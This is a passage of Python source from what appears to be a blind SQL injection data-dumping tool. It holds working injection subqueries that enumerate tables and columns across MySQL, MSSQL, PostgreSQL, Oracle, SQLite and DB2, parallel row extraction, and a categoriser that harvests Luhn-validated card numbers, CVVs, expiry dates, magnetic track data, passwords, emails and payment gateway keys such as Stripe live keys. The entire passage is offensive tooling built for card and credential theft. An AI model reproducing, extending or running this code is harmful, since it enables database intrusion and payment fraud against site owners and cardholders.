                    tables = [t.strip() for t in batch.split(',') if t.strip()]
                    if tables:
                        logger.info(f"[v11] LISTAGG batch (Oracle): {len(tables)} tables")
                        return tables
            except Exception as e:
                logger.debug(f"[v11] LISTAGG batch (Oracle) failed, falling back: {e}")

        # First get table count
        if dbms in ("mysql", ""):
            count_expr = (
                f"(SELECT COUNT(*) FROM information_schema.tables "
                f"WHERE table_schema=database())"
            )
            item_template = (
                f"(SELECT table_name FROM information_schema.tables "
                f"WHERE table_schema=database() LIMIT {{offset}},1)"
            )
        elif dbms == "mssql":
            count_expr = "(SELECT COUNT(*) FROM sysobjects WHERE xtype='U')"
            item_template = (
                "(SELECT TOP 1 name FROM (SELECT TOP {n} name FROM sysobjects "
                "WHERE xtype='U' ORDER BY name) AS T ORDER BY name DESC)"
            )
        elif dbms == "postgresql":
            count_expr = (
                "(SELECT COUNT(*) FROM information_schema.tables "
                "WHERE table_schema='public')"
            )
            item_template = (
                "(SELECT table_name FROM information_schema.tables "
                "WHERE table_schema='public' LIMIT 1 OFFSET {offset})"
            )
        elif dbms == "oracle":
            count_expr = "(SELECT COUNT(*) FROM user_tables)"
            item_template = (
                "(SELECT table_name FROM (SELECT table_name, ROWNUM rn "
                "FROM user_tables) WHERE rn={offset_1})"
            )
        elif dbms == "sqlite":
            count_expr = (
                "(SELECT COUNT(*) FROM sqlite_master "
                "WHERE type='table' AND name NOT LIKE 'sqlite_%')"
            )
            item_template = (
                "(SELECT name FROM sqlite_master "
                "WHERE type='table' AND name NOT LIKE 'sqlite_%' "
                "LIMIT 1 OFFSET {offset})"
            )
        # v7.2 M1: DB2 table enumeration
        elif dbms == "db2":
            count_expr = (
                "(SELECT COUNT(*) FROM SYSCAT.TABLES "
                "WHERE TABSCHEMA=CURRENT SCHEMA AND TYPE='T')"
            )
            item_template = (
                "(SELECT TABNAME FROM SYSCAT.TABLES "
                "WHERE TABSCHEMA=CURRENT SCHEMA AND TYPE='T' "
                "ORDER BY TABNAME OFFSET {offset} ROWS FETCH FIRST 1 ROWS ONLY)"
            )
        else:
            count_expr = (
                "(SELECT COUNT(*) FROM information_schema.tables "
                "WHERE table_schema=database())"
            )
            item_template = (
                "(SELECT table_name FROM information_schema.tables "
                "WHERE table_schema=database() LIMIT {offset},1)"
            )
        
        table_count = await ext.extract_int(count_expr, max_val=500)
        table_count = min(table_count, 100)  # Cap at 100 tables
        logger.info(f"Blind: {table_count} tables to enumerate")
        
        tables = []
        for i in range(table_count):
            if dbms == "mssql":
                expr = item_template.format(n=i+1)
            elif dbms == "oracle":
                expr = item_template.format(offset_1=i+1)
            else:
                expr = item_template.format(offset=i)
            
            name = await ext.extract_string(expr, max_len=64)
            if name:
                tables.append(name)
                logger.debug(f"  Table {i+1}/{table_count}: {name}")
            else:
                break
        
        return tables

    async def _enumerate_columns(self, ext: BlindExtractor, dbms: str,
                                  db_name: str, table: str) -> List[str]:
        """Enumerate column names for a specific table.
        
        v7.2 D10: MySQL/MariaDB batch via GROUP_CONCAT before per-column fallback.
        """
        # D10: MySQL batch column extraction via GROUP_CONCAT
        if dbms in ("mysql", ""):
            try:
                batch = await ext.extract_string(
                    f"(SELECT GROUP_CONCAT(column_name SEPARATOR ',') "
                    f"FROM information_schema.columns "
                    f"WHERE table_schema=database() AND table_name='{table}')",
                    max_len=1024,
                )
                if batch:
                    cols = [c.strip() for c in batch.split(',') if c.strip()]
                    if cols:
                        logger.info(f"[D.10] GROUP_CONCAT batch: {len(cols)} columns for {table}")
                        return cols
            except Exception as e:
                logger.debug(f"[D.10] Column GROUP_CONCAT failed, falling back: {e}")

        # v11: PostgreSQL batch columns via STRING_AGG
        if dbms == "postgresql":
            try:
                batch = await ext.extract_string(
                    f"(SELECT STRING_AGG(column_name,',' ORDER BY ordinal_position) "
                    f"FROM information_schema.columns "
                    f"WHERE table_schema='public' AND table_name='{table}')",
                    max_len=1024,
                )
                if batch:
                    cols = [c.strip() for c in batch.split(',') if c.strip()]
                    if cols:
                        logger.info(f"[v11] STRING_AGG batch (PG): {len(cols)} columns for {table}")
                        return cols
            except Exception as e:
                logger.debug(f"[v11] PG column STRING_AGG failed, falling back: {e}")

        # v11: MSSQL batch columns via STRING_AGG or FOR XML
        if dbms == "mssql":
            try:
                batch = await ext.extract_string(
                    f"(SELECT STRING_AGG(column_name,',') FROM information_schema.columns "
                    f"WHERE table_name='{table}')",
                    max_len=1024,
                )
                if batch:
                    cols = [c.strip() for c in batch.split(',') if c.strip()]
                    if cols:
                        logger.info(f"[v11] STRING_AGG batch (MSSQL): {len(cols)} columns for {table}")
                        return cols
            except Exception as e:
                logger.debug(f"[v11] MSSQL column STRING_AGG failed: {e}")
            try:
                batch = await ext.extract_string(
                    f"(SELECT STUFF((SELECT ',' + column_name FROM information_schema.columns "
                    f"WHERE table_name='{table}' ORDER BY ordinal_position "
                    f"FOR XML PATH('')),1,1,''))",
                    max_len=1024,
                )
                if batch:
                    cols = [c.strip() for c in batch.split(',') if c.strip()]
                    if cols:
                        logger.info(f"[v11] FOR XML batch (MSSQL): {len(cols)} columns for {table}")
                        return cols
            except Exception as e:
                logger.debug(f"[v11] MSSQL FOR XML column batch failed: {e}")

        # v11: Oracle batch columns via LISTAGG
        if dbms == "oracle":
            try:
                batch = await ext.extract_string(
                    f"(SELECT LISTAGG(column_name,',') WITHIN GROUP(ORDER BY column_id) "
                    f"FROM user_tab_columns WHERE table_name=UPPER('{table}'))",
                    max_len=1024,
                )
                if batch:
                    cols = [c.strip() for c in batch.split(',') if c.strip()]
                    if cols:
                        logger.info(f"[v11] LISTAGG batch (Oracle): {len(cols)} columns for {table}")
                        return cols
            except Exception as e:
                logger.debug(f"[v11] Oracle LISTAGG column batch failed: {e}")

        if dbms in ("mysql", ""):
            count_expr = (
                f"(SELECT COUNT(*) FROM information_schema.columns "
                f"WHERE table_schema=database() AND table_name='{table}')"
            )
            item_template = (
                f"(SELECT column_name FROM information_schema.columns "
                f"WHERE table_schema=database() AND table_name='{table}' "
                f"LIMIT {{offset}},1)"
            )
        elif dbms == "mssql":
            count_expr = (
                f"(SELECT COUNT(*) FROM information_schema.columns "
                f"WHERE table_name='{table}')"
            )
            item_template = (
                f"(SELECT TOP 1 column_name FROM (SELECT TOP {{n}} column_name "
                f"FROM information_schema.columns WHERE table_name='{table}' "
                f"ORDER BY ordinal_position) AS T ORDER BY ordinal_position DESC)"
            )
        elif dbms == "postgresql":
            count_expr = (
                f"(SELECT COUNT(*) FROM information_schema.columns "
                f"WHERE table_schema='public' AND table_name='{table}')"
            )
            item_template = (
                f"(SELECT column_name FROM information_schema.columns "
                f"WHERE table_schema='public' AND table_name='{table}' "
                f"LIMIT 1 OFFSET {{offset}})"
            )
        elif dbms == "oracle":
            count_expr = (
                f"(SELECT COUNT(*) FROM user_tab_columns "
                f"WHERE table_name=UPPER('{table}'))"
            )
            item_template = (
                f"(SELECT column_name FROM (SELECT column_name, ROWNUM rn "
                f"FROM user_tab_columns WHERE table_name=UPPER('{table}')) "
                f"WHERE rn={{offset_1}})"
            )
        elif dbms == "sqlite":
            # SQLite doesn't have information_schema — use pragma
            # We'll use a subquery trick
            count_expr = (
                f"(SELECT COUNT(*) FROM pragma_table_info('{table}'))"
            )
            item_template = (
                f"(SELECT name FROM pragma_table_info('{table}') "
                f"LIMIT 1 OFFSET {{offset}})"
            )
        # v7.2 M1: DB2 column enumeration
        elif dbms == "db2":
            count_expr = (
                f"(SELECT COUNT(*) FROM SYSCAT.COLUMNS "
                f"WHERE TABSCHEMA=CURRENT SCHEMA AND TABNAME=UPPER('{table}'))"
            )
            item_template = (
                f"(SELECT COLNAME FROM SYSCAT.COLUMNS "
                f"WHERE TABSCHEMA=CURRENT SCHEMA AND TABNAME=UPPER('{table}') "
                f"ORDER BY COLNO OFFSET {{offset}} ROWS FETCH FIRST 1 ROWS ONLY)"
            )
        else:
            count_expr = (
                f"(SELECT COUNT(*) FROM information_schema.columns "
                f"WHERE table_schema=database() AND table_name='{table}')"
            )
            item_template = (
                f"(SELECT column_name FROM information_schema.columns "
                f"WHERE table_schema=database() AND table_name='{table}' "
                f"LIMIT {{offset}},1)"
            )
        
        col_count = await ext.extract_int(count_expr, max_val=200)
        col_count = min(col_count, 50)  # Cap at 50 columns
        
        columns = []
        for i in range(col_count):
            if dbms == "mssql":
                expr = item_template.format(n=i+1)
            elif dbms == "oracle":
                expr = item_template.format(offset_1=i+1)
            else:
                expr = item_template.format(offset=i)
            
            name = await ext.extract_string(expr, max_len=64)
            if name:
                columns.append(name)
            else:
                break
        
        return columns

    async def _get_row_count(self, ext: BlindExtractor, dbms: str,
                              table: str, db_name: str) -> int:
        """Get the number of rows in a table."""
        if not _SAFE_SQL_IDENT.match(table):
            return 0
        return await ext.extract_int(f"(SELECT COUNT(*) FROM {table})", max_val=10000)

    # ==================== DATA EXTRACTION ====================

    def _build_row_col_expr(self, dbms: str, table: str, col: str, row_idx: int) -> str:
        """v5.0: Build the SQL expression to extract a single cell value."""
        # Validate identifiers to prevent injection
        if not _SAFE_SQL_IDENT.match(table) or not _SAFE_SQL_IDENT.match(col):
            return "(SELECT NULL)"
        if dbms in ("mysql", "", "sqlite"):
            return f"(SELECT {col} FROM {table} LIMIT {row_idx},1)"
        elif dbms == "mssql":
            return (
                f"(SELECT TOP 1 CAST({col} AS VARCHAR(MAX)) FROM "
                f"(SELECT {col}, ROW_NUMBER() OVER (ORDER BY (SELECT 1)) AS rn "
                f"FROM {table}) AS T WHERE rn={row_idx+1})"
            )
        elif dbms == "postgresql":
            return f"(SELECT {col}::text FROM {table} LIMIT 1 OFFSET {row_idx})"
        elif dbms == "oracle":
            return (
                f"(SELECT {col} FROM (SELECT {col}, ROWNUM rn "
                f"FROM {table}) WHERE rn={row_idx+1})"
            )
        # v7.2 M1: DB2 row extraction
        elif dbms == "db2":
            return (
                f"(SELECT CAST({col} AS VARCHAR(512)) FROM {table} "
                f"OFFSET {row_idx} ROWS FETCH FIRST 1 ROWS ONLY)"
            )
        else:
            return f"(SELECT {col} FROM {table} LIMIT {row_idx},1)"

    async def _extract_single_row(self, ext: BlindExtractor, dbms: str,
                                   table: str, columns: List[str],
                                   row_idx: int) -> Optional[Dict]:
        """v5.0: Extract all columns for a single row IN PARALLEL."""
        col_sem = asyncio.Semaphore(self._col_concurrency)
        
        async def extract_col(col: str) -> tuple:
            async with col_sem:
                expr = self._build_row_col_expr(dbms, table, col, row_idx)
                value = await ext.extract_string(expr, max_len=self.max_string_len)
                return col, value
        
        results = await asyncio.gather(*[extract_col(c) for c in columns], return_exceptions=True)
        
        row = {}
        empty = True
        for r in results:
            if isinstance(r, Exception):
                logger.debug(f"[BlindDumper] Column extract error: {r}")
                continue
            col, value = r
            row[col] = value
            if value:
                empty = False
        return None if empty else row

    async def _extract_rows(self, ext: BlindExtractor, dbms: str, db_name: str,
                             table: str, columns: List[str],
                             max_rows: int,
                             progress_callback: Callable[[str], Awaitable[None]] = None) -> List[Dict]:
        """v5.0: Extract rows with PARALLEL row + column extraction.
        
        - Up to _row_concurrency rows extracted simultaneously
        - Within each row, all columns extracted in parallel
        - Progress reported every 10 rows
        - Early termination on consecutive empty rows
        """
        row_sem = asyncio.Semaphore(self._row_concurrency)
        results_by_idx = {}
        empty_streak = 0
        MAX_EMPTY_STREAK = 5  # v7.2 D2: Raised from 3 → 5 for better coverage
        
        # Process rows in batches for proper early termination
        batch_size = self._row_concurrency
        rows = []
        
        for batch_start in range(0, max_rows, batch_size):
            batch_end = min(batch_start + batch_size, max_rows)
            
            async def extract_row_wrapper(idx: int) -> tuple:
                async with row_sem:
                    row = await self._extract_single_row(ext, dbms, table, columns, idx)
                    return idx, row
            
            batch_results = await asyncio.gather(
                *[extract_row_wrapper(i) for i in range(batch_start, batch_end)],
                return_exceptions=True,
            )
            batch_results = [r for r in batch_results if not isinstance(r, Exception)]
            
            # Process batch results in order
            found_empty = False
            for idx, row in sorted(batch_results, key=lambda x: x[0]):
                if row is None:
                    empty_streak += 1
                    if empty_streak >= MAX_EMPTY_STREAK:
                        found_empty = True
                        break
                else:
                    empty_streak = 0
                    rows.append(row)
            
            if found_empty:
                break
            
            # Progress report every batch
            if progress_callback and rows:
                await progress_callback(
                    f"    ⏳ {table}: {len(rows)} rows extracted ({ext.stats.requests_made} reqs)"
                )
        
        return rows

    # ==================== DATA CATEGORIZATION ====================

    def _categorize_row(self, row: Dict[str, str], result: BlindDumpResult):
        """Categorize extracted data into cards, credentials, and gateway keys.

        Delegates to the shared ``categorize_row()`` in auto_dumper so that
        every injection method applies the exact same extraction patterns
        (Stripe/AWS/tokenized/Adyen/Square/Flutterwave keys, Luhn-validated
        card numbers, masked PANs, Track1/Track2 data, credential columns,
        gateway key columns — all in one canonical function).
        """
        if _categorize_row_shared is not None:
            cat = _categorize_row_shared(row)
            result.card_data.extend(cat["card_data"])
            result.credentials.extend(cat["credentials"])
            result.gateway_keys.extend(cat["gateway_keys"])
            return

        # ── Fallback: inline logic (only used if auto_dumper import fails) ──
        row_lower = {k.lower(): v for k, v in row.items()}
        
        card_entry = {}
        for col, val in row_lower.items():
            if not val:
                continue
            clean_val = re.sub(r'[\s\-]', '', val)
            if re.match(r'^\d{13,19}$', clean_val) and self._luhn_check(clean_val):
                card_entry["card_number"] = val
            elif re.match(r'^\d{3,4}$', val) and any(k in col for k in ["cvv", "cvc", "security", "code"]):
                card_entry["cvv"] = val
            elif any(k in col for k in ["expir", "exp", "valid"]):
                card_entry["expiry"] = val
            elif any(k in col for k in ["holder", "cardholder", "name_on"]):
                card_entry["cardholder"] = val
            if ALL_TRACK_PATTERNS:
                for track_pat, track_type in ALL_TRACK_PATTERNS:
                    if track_pat.search(val):
                        card_entry["track_data"] = val
                        card_entry["track_type"] = track_type
                        break
        
        if card_entry.get("card_number") or card_entry.get("track_data"):
            result.card_data.append(card_entry)
        
        cred_entry = {}
        for col, val in row_lower.items():
            if not val:
                continue
            if any(k in col for k in ["password", "passwd", "pwd", "pass", "hash", "secret"]):
                cred_entry["password"] = val
            elif any(k in col for k in ["email", "mail"]):
                cred_entry["email"] = val
            elif any(k in col for k in ["username", "user", "login", "uname"]):
                cred_entry["username"] = val
        
        if cred_entry.get("password") or (cred_entry.get("email") and cred_entry.get("username")):
            result.credentials.append(cred_entry)
        
        for col, val in row_lower.items():
            if not val or len(val) < 8:
                continue
            if any(k in col for k in [
                "stripe", "braintree", "paypal", "api_key", "apikey",
                "secret_key", "merchant", "private_key", "access_token",
                "client_id", "client_secret", "consumer_key",
            ]):
                result.gateway_keys.append({
                    "column": col, "value": val, "source": "blind_dump",
                })
            if re.match(r'^(sk_live_|pk_live_|sk_test_|pk_test_)', val):
                result.gateway_keys.append({
                    "column": col, "value": val, "source": "blind_dump",
                })

    @staticmethod
    def _luhn_check(number: str) -> bool:
        """Validate a card number with the Luhn algorithm."""
        try:
            digits = [int(d) for d in number]
            odd_digits = digits[-1::-2]
            even_digits = digits[-2::-2]
            total = sum(odd_digits)
            for d in even_digits:
                total += sum(divmod(d * 2, 10))
            return total % 10 == 0
        except (ValueError, IndexError):
            return False
